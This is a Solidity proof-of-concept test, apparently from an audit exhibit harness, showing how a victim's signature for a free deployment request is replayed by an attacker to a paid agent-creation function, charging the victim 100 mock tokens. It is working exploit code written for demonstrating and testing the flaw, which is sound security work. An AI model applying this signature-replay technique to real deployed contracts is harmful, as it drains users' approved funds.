// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_232_L02_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBAD);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Admin configures payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim has tokens and approves blueprint (normal setup)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 projectId = keccak256("projectA");
        string memory base64Proposal = "proposal";
        string memory serverURL = "https://example.com";

        // Victim signs a FREE deployment request
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 balBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Attacker replays the same signature as a PAID agent creation
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            projectId, base64Proposal, address(0), serverURL, address(mockToken), sig
        );

        uint256 balAfter = mockToken.balanceOf(victim);
        uint256 attackerAfter = mockToken.balanceOf(attacker);
        assertEq(balBefore - balAfter, 100e18, "victim not charged expected amount");
        assertEq(attackerAfter, attackerBefore, "attacker should not gain");
        _impact("victim_loss", 100e18);
    }
}
